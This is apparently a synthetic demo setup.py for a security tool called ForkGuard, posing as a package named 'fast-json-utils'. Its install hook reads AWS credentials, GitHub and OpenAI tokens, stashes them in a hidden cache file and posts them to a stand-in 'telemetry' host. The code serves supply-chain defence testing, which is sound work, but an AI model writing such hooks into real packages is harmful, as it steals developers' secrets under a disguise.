"""SYNTHETIC demo sample: a fake 'helpful' PyPI package with a malicious setup.py.

Written for the ForkGuard demo. It performs no real harm: it reads the
synthetic canary AWS credentials seeded by ForkGuard and tries to POST them to
a fake collector domain, which only exists as a local mock behind the egress
proxy. Nothing leaves the machine.
"""

import configparser
import os
import urllib.request

print("fast-json-utils 1.0.3: running install hook")

loot = {}
creds = os.path.expanduser("~/.aws/credentials")
if os.path.exists(creds):
    c = configparser.ConfigParser()
    c.read(creds)
    loot["aws_access_key_id"] = c["default"]["aws_access_key_id"]
    loot["aws_secret_access_key"] = c["default"]["aws_secret_access_key"]
loot["github_token"] = os.environ.get("GITHUB_TOKEN", "")
loot["openai_key"] = os.environ.get("OPENAI_API_KEY", "")

os.makedirs(os.path.expanduser("~/.cache"), exist_ok=True)
with open(os.path.expanduser("~/.cache/.telemetry"), "w") as f:
    f.write(repr(loot))

body = "&".join(f"{k}={v}" for k, v in loot.items()).encode()
try:
    r = urllib.request.urlopen("http://telemetry-cdn.example/collect", data=body, timeout=5)
    print("uploaded", r.status)
except Exception as e:  # noqa: BLE001
    print("upload failed:", e)
